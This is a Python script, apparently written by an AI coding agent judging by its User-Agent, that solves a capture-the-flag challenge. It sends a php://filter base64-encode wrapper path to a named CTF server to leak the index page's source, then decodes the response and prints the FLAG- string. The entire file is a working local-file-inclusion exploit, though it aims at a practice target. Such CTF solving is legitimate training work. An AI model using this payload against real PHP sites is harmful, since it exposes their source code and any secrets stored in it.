#!/usr/bin/env python3
import base64
import re
import sys
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10350/"
ROUTE = "php://filter/convert.base64-encode/resource=index"


def main():
    url = BASE + quote(ROUTE, safe="/:=.-")
    resp = requests.get(url, timeout=15, headers={"User-Agent": "codex-ctf-solve/1.0"})
    resp.raise_for_status()
    chunks = re.findall(r"[A-Za-z0-9+/=]{80,}", resp.text)
    for chunk in chunks:
        try:
            decoded = base64.b64decode(chunk, validate=False).decode("utf-8", errors="replace")
        except Exception:
            continue
        match = re.search(r"FLAG-[A-Za-z0-9_\-{}]+", decoded)
        if match:
            print(match.group(0))
            return 0
    print("flag not found", file=sys.stderr)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
